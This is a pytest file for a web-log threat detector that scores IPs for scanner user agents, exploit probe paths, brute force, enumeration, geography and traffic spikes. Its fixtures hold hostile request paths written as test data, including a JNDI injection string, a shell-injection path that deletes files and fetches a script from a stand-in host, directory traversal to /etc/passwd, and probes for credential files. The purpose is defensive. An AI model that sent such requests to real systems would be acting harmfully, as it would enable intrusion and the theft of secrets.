"""Detection rules and scoring, on fixture rows (no database)."""

from collections import Counter
from datetime import UTC, datetime, timedelta

import pytest

from tcop.config import Settings
from tcop.detect import rules
from tcop.detect.jobs import Setup, backfill_windows
from tcop.detect.rules import Config, Context, Row
from tcop.detect.score import Thresholds, parse_weights, score

NOW = datetime(2026, 11, 28, 12, 0, tzinfo=UTC)
SINCE = NOW - timedelta(hours=24)
BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/150.0 Safari/537.36"


def row(ip="11.0.0.1", path="/", status=200, ua=BROWSER, count=1, host="app.example.com",
        minute=None, country="US", bytes_out=0) -> Row:  # fmt: skip
    return Row(ip, minute or NOW - timedelta(hours=1), host, path, "GET", status, ua, count,
               country, bytes_out)  # fmt: skip


def ctx(*rows_, **kw) -> Context:
    return Context(since=SINCE, until=NOW, rows=list(rows_), **kw)


def hits(rule, c: Context) -> dict[str, rules.Hit]:
    return {h.subject: h for h in rule(c)}


# --- scoring ------------------------------------------------------------------------------


def test_thresholds():
    t = Thresholds(40, 100)
    assert [t.verdict(s) for s in (0, 39, 40, 99, 100, 250)] == [
        None,
        None,
        "suspicious",
        "suspicious",
        "malicious",
        "malicious",
    ]


def test_weights_parse_and_reject_nonsense():
    w = parse_weights("geo=0.5, cf_blocked=0")
    assert w["geo"] == 0.5 and w["cf_blocked"] == 0 and w["exploit_path"] == 1
    for bad in ("nope=1", "geo", "geo=-1", "geo=x"):
        with pytest.raises(ValueError):
            parse_weights(bad)


def test_points_add_up_with_weights_and_zero_turns_a_rule_off():
    c = ctx(
        row(path="/.env", ua="sqlmap/1.8"),
        row(path="/.git/config", ua="sqlmap/1.8"),
        row(ip="11.0.0.2"),
    )
    scores = score(c, parse_weights(""))
    s = scores[("ip", "11.0.0.1")]
    assert s.score == 100 + 40 + 40  # attack tool UA, two probe kinds
    assert [e["rule"] for e in s.evidence(parse_weights(""))] == ["scanner_ua", "exploit_path"]
    assert ("ip", "11.0.0.2") not in scores  # a browser asking for / scores nothing

    weighted = score(c, parse_weights("scanner_ua=0,exploit_path=0.5"))
    assert weighted[("ip", "11.0.0.1")].score == 40


def test_setup_validates_settings():
    base = {"database_url": "postgresql://x"}
    s = Setup(Settings(**base, home_countries="us, ca", allow_ips="11.0.0.0/24"))
    assert s.config.home_countries == {"US", "CA"} and str(s.allow[0]) == "11.0.0.0/24"
    for bad in (
        {"home_countries": "USA"},
        {"allow_ips": "nope"},
        {"rule_weights": "geo=lots"},
        {"extra_probe_paths": "(unclosed"},
        {"suspicious_score": 100, "malicious_score": 100},
    ):
        with pytest.raises(ValueError):
            Setup(Settings(**base, **bad))


def test_backfill_covers_stored_days_before_the_live_window():
    assert backfill_windows(None, NOW) == []
    windows = backfill_windows(NOW - timedelta(days=3, hours=5), NOW)
    assert len(windows) == 3
    assert windows[-1] == (NOW - timedelta(days=2), NOW - timedelta(days=1))
    assert windows[0][0] < NOW - timedelta(days=3, hours=5)


# --- feed_hit and scanner_ua --------------------------------------------------------------


def test_feed_hit():
    c = ctx(
        row(ip="11.0.0.1"),
        row(ip="11.0.0.2"),
        row(ip="11.0.0.3"),
        row(ip="11.0.0.4"),
        feeds={"11.0.0.1": ["firehol_level1"], "11.0.0.2": ["a", "b", "c", "d"]},
        abuse={"11.0.0.3": (95, 40), "11.0.0.4": (10, 1)},
    )
    found = hits(rules.feed_hit, c)
    assert found["11.0.0.1"].points == 40 and "firehol_level1" in found["11.0.0.1"].summary
    assert found["11.0.0.2"].points == 100  # capped
    assert found["11.0.0.3"].points == 60 and "AbuseIPDB 95%" in found["11.0.0.3"].summary
    assert "11.0.0.4" not in found  # low confidence


@pytest.mark.parametrize(
    ("ua", "points"),
    [
        ("sqlmap/1.7.2#stable (https://sqlmap.org)", 100),
        ("Mozilla/5.0 (compatible; Nuclei - Open-source project)", 100),
        ("Mozilla/5.0 zgrab/0.x", 60),
        ("masscan/1.3 (https://github.com/robertdavidgraham/masscan)", 60),
        ("Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", 40),
        ("Expanse, a Palo Alto Networks company, searches across the global IPv4 space", 40),
        ("python-requests/2.32.4", 10),
        ("Go-http-client/1.1", 10),
        ("", 10),
        (BROWSER, None),
        ("Mozilla/5.0 (iPhone; CPU iPhone OS 18_7 like Mac OS X) Mobile/15E148", None),
        ("Dalvik/2.1.0 (Linux; U; Android 17; Pixel 11 Pro Build/CD1A.261005.003)", None),
    ],
)
def test_user_agents(ua, points):
    c = rules.classify_ua(ua)
    assert (c[0] if c else None) == points


def test_scanner_ua_takes_the_worst_user_agent():
    found = hits(rules.scanner_ua, ctx(row(ua=""), row(ua="Mozilla/5.0 zgrab/0.x"), row(ip="b")))
    assert found["11.0.0.1"].points == 60 and "zgrab" in found["11.0.0.1"].summary
    assert "b" not in found


# --- exploit_path -------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("path", "kind"),
    [
        ("/.env", "dotenv"),
        ("/api/.env.production", "dotenv"),
        ("/.git/HEAD", "vcs"),
        ("/wp-login.php", "wordpress"),
        ("/blog/xmlrpc.php", "wordpress"),
        ("/phpmyadmin/index.php", "db_admin"),
        ("/cgi-bin/luci/;stok=/locale", "cgi_bin"),
        ("/static/..%2f..%2f..%2fetc/passwd", "traversal"),
        ("/%252e%252e/%252e%252e/etc/passwd", "traversal"),
        ("/actuator/env", "spring_actuator"),
        ("/boaform/admin/formLogin", "router_exploits"),
        ("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "phpunit"),
        ("/${jndi:ldap://x.test/a}", "injection"),
        ("/shell?cd+/tmp;rm+-rf+*;wget+http://x.test/a.sh", "router_exploits"),
        ("/remote/fgt_lang", "vpn_appliances"),
        ("/containers/json", "docker_api"),
        ("/.aws/credentials", "secret_files"),
        ("/backup.sql", "backups"),
    ],
)
def test_probe_paths(path, kind):
    assert kind in [p.name for p in rules.match_probes(path, rules.PROBES)]


@pytest.mark.parametrize(
    "path",
    [
        "/",
        "/favicon.ico",
        "/api/assets/00000000-1111-4222-8333-444444444444/original",
        "/api/assets//thumbnail",
        "/share/AbCdEfGhIjKlMnOpQrStUvWxYz0123456789_-AbCdEfGhIjKlMnOpQrStUvWxYz012",
        "/index.php/apps/files/",
        "/remote.php/dav/files/me/photo.jpg",
        "/status.php",
        "/api/server/version",
        "/environment",
        "/settings/env-vars",
        "/photos/export.zip",
        "/api/v1/info",
    ],
)
def test_ordinary_paths_are_not_probes(path):
    assert rules.match_probes(path, rules.PROBES) == []


def test_exploit_path_adds_up_kinds_once_each():
    c = ctx(row(path="/.env", count=3), row(path="/.env.bak"), row(path="/wp-login.php"))
    h = hits(rules.exploit_path, c)["11.0.0.1"]
    assert h.points == 40 + 25
    assert h.details["requests"] == 5 and h.details["kinds"] == ["dotenv", "wordpress"]


def test_extra_probe_paths():
    probes = rules.parse_extra_probes(r"/secret-admin=50, ^/old-app/")
    assert [p.points for p in probes] == [50, 30]
    c = ctx(row(path="/old-app/login"), config=Config(probes=probes))
    assert hits(rules.exploit_path, c)["11.0.0.1"].points == 30
    with pytest.raises(ValueError):
        rules.parse_extra_probes("[nope")


# --- brute_force and enumeration ----------------------------------------------------------


def minutes(n, start=NOW - timedelta(hours=2)):
    return [start + timedelta(minutes=i) for i in range(n)]


def test_brute_force_needs_the_denials_within_10_minutes():
    burst = [row(status=401, minute=m, count=2) for m in minutes(5)]  # 10 in 5 minutes
    spread = [row(ip="b", status=401, minute=m) for m in minutes(30)[::3]]  # 10 in 30 minutes
    found = hits(rules.brute_force, ctx(*burst, *spread))
    assert found["11.0.0.1"].points == 60 and found["11.0.0.1"].details["denied"] == 10
    assert "b" not in found

    heavy = [row(status=403, minute=m, count=10) for m in minutes(5)]  # 50: 5x the threshold
    assert hits(rules.brute_force, ctx(*heavy))["11.0.0.1"].points == 100
    # Per hostname: denials spread over two hosts don't add up.
    split = [row(status=401, host=f"h{i % 2}", minute=NOW - timedelta(hours=1)) for i in range(18)]
    assert hits(rules.brute_force, ctx(*split)) == {}


def test_enumeration_counts_distinct_404_paths():
    # 25 paths in 5 minutes; one path 50 times; 24 paths over 2 hours.
    guesses = [row(path=f"/x{i}", status=404, minute=minutes(5)[i % 5]) for i in range(25)]
    same = [row(ip="b", path="/favicon.ico", status=404, count=50)]
    slow = [row(ip="c", path=f"/y{i}", status=404, minute=m) for i, m in
            enumerate(minutes(120)[::5])]  # fmt: skip
    found = hits(rules.enumeration, ctx(*guesses, *same, *slow))
    assert set(found) == {"11.0.0.1"}
    assert found["11.0.0.1"].details["paths_404"] == 25


def test_enumeration_threshold():
    fast = [row(path=f"/x{i}", status=404, minute=NOW - timedelta(hours=1)) for i in range(25)]
    found = hits(rules.enumeration, ctx(*fast))
    assert found["11.0.0.1"].points == 40 and found["11.0.0.1"].details["paths_404"] == 25
    assert hits(rules.enumeration, ctx(*fast, config=Config(enumeration_threshold=30))) == {}


# --- geo ----------------------------------------------------------------------------------


def test_geo_home_countries():
    c = ctx(row(country="US"), row(ip="b", country="RU"), row(ip="c", country="XX"),
            config=Config(home_countries=frozenset({"US"})))  # fmt: skip
    found = hits(rules.geo, c)
    assert set(found) == {"b"} and found["b"].points == 10
    # Blank TCOP_HOME_COUNTRIES: that part is off.
    assert hits(rules.geo, ctx(row(country="RU"))) == {}


def test_geo_first_visit_from_a_country_needs_history():
    old = {"app.example.com": NOW - timedelta(days=10), "new.example.com": SINCE}
    c = ctx(
        row(country="US"),
        row(ip="b", country="BR"),
        row(ip="c", country="BR", host="new.example.com"),
        seen_before={("app.example.com", "US")},
        host_first_seen=old,
    )
    found = hits(rules.geo, c)
    assert set(found) == {"b"}  # US was seen before; new.example.com is too new to judge
    assert found["b"].details["first_visits"] == [{"host": "app.example.com", "country": "BR"}]


# --- volume_spike, unknown_host, cf_blocked -----------------------------------------------


def hourly(days: int, usual: int, spike: int | None, at: datetime) -> dict:
    out = {at - timedelta(days=d): (usual, 0) for d in range(1, days + 1)}
    if spike is not None:
        out[at] = (spike, 0)
    return out


def test_volume_spike():
    hour = NOW - timedelta(hours=3)
    c = ctx(
        hourly={
            "busy.example.com": hourly(7, 300, 5000, hour),
            "steady.example.com": hourly(7, 300, 1200, hour),  # only 4x usual
            "quiet.example.com": hourly(7, 0, 900, hour),  # under the minimum
            "young.example.com": hourly(2, 10, 5000, hour),  # only 2 days of history
        }
    )
    found = hits(rules.volume_spike, c)
    assert set(found) == {"busy.example.com"}
    h = found["busy.example.com"]
    assert h.kind == "host" and h.points == 40
    assert h.details["hours"][0]["baseline_requests"] == 300
    assert h.details["hours"][0]["top_ips"] == []  # no request rows in this fixture
    # Acknowledged after that hour: it no longer counts.
    c.host_acked = {"busy.example.com": hour + timedelta(minutes=30)}
    assert hits(rules.volume_spike, c) == {}


def test_volume_spike_by_bytes():
    hour = NOW - timedelta(hours=3)
    data = {hour - timedelta(days=d): (10, 10 * 1024**2) for d in range(1, 8)}
    data[hour] = (12, 2 * 1024**3)
    big = row(host="h", minute=hour + timedelta(minutes=5), count=12, bytes_out=2 * 1024**3)
    found = hits(rules.volume_spike, ctx(big, hourly={"h": data}))
    assert found["h"].details["hours"][0]["top_ips"] == [{"ip": "11.0.0.1", "requests": 12}]


def test_unknown_host():
    c = ctx(
        row(host="app.example.com"),
        row(ip="b", host="old.example.com"),
        row(ip="c", host="x.wild.example.com"),
        ingress=["app.example.com", "*.wild.example.com"],
    )
    assert set(hits(rules.unknown_host, c)) == {"b"}
    assert hits(rules.unknown_host, ctx(row(host="old.example.com"))) == {}  # no inventory


def test_cf_blocked_ignores_passive_actions():
    c = ctx(cf_actions={"a": Counter(block=3, log=1), "b": Counter(log=5)})
    found = hits(rules.cf_blocked, c)
    assert set(found) == {"a"} and found["a"].details["actions"] == {"block": 3}
